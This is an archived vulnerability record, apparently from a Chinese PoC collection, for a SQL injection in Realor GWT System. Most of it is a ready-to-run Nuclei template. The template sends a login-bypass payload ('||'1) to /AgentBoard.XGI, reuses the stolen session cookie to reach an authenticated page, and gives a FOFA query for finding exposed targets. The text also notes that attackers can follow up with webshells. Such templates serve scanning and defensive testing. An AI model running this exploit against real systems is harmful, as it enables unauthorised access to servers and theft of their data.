---
title: 'realor-gwt-system-sqli: Realor GWT System SQL injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Realor GWT System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/realor/realor-gwt-system-sqli.yaml
biupoc_url: https://poc.biu.life/ti/MkWs37jl5Ku0ZkBwyBHzOS0GlZE4SgO26FtEsapoUR9ZMicmWYj_C5Ymt66re7eFY9UBO8UlwHN3tOZirq5H-PQHFrih3PeD
references:
- https://github.com/mastersir-lab/realor-gwt-system-sql-injection
---

# realor-gwt-system-sqli: Realor GWT System SQL injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MkWs37jl5Ku0ZkBwyBHzOS0GlZE4SgO26FtEsapoUR9ZMicmWYj_C5Ymt66re7eFY9UBO8UlwHN3tOZirq5H-PQHFrih3PeD) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Realor GWT System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Realor GWT System system improperly handles the security of data passed by users, resulting in a SQL injection vulnerability. Remote and unauthorized attackers can use this vulnerability to obtain sensitive information in the database, and can further write webshell backdoors. Access, the attacker can execute arbitrary malicious code on the target server and gain system privileges.

## PoC

```yaml
id: realor-gwt-system-sqli

info:
  name: Realor GWT System SQL injection
  author: SleepingBag945
  severity: high
  description: |
    Realor GWT System system improperly handles the security of data passed by users, resulting in a SQL injection vulnerability. Remote and unauthorized attackers can use this vulnerability to obtain sensitive information in the database, and can further write webshell backdoors. Access, the attacker can execute arbitrary malicious code on the target server and gain system privileges.
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/realor-gwt-system-sql-injection.yaml
  classification:
    cwe-id: CWE-89
  metadata:
    verified: "true"
    max-request: 2
    fofa-query: app="REALOR-天翼应用虚拟化系统"
  tags: realor,sqli,vuln

http:
  - raw:
      - |
        GET /AgentBoard.XGI?user='||'1&cmd=UserLogin HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /Board.XGI HTTP/1.1
        Cookie: PHPSESSID={{cookie}}
        Host: {{Hostname}}

    extractors:
      - type: regex
        name: cookie
        internal: true
        part: header
        group: 1
        regex:
          - 'PHPSESSID=(.*?);'
    matchers:
      - type: dsl
        dsl:
          - 'contains(body_1,"CustomInfo") && contains(header_1,"PHPSESSID")'
          - 'contains(body_2,"src=\"custom/")'
        condition: and
# digest: 4a0a00473045022100981582612f842ffd8a8223598cf61f3839022131b32d0f67f1a45c615ea9c49502204d0b5fd5c21428494d78d6f499ac52762214cee57b6487e0ddac21a8b430a5b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_realor-gwt-system-sqli-realor-gwt-system-sql-injection.yaml`](../../pocs/2025/2025_realor-gwt-system-sqli-realor-gwt-system-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/realor/realor-gwt-system-sqli.yaml
- https://github.com/mastersir-lab/realor-gwt-system-sql-injection
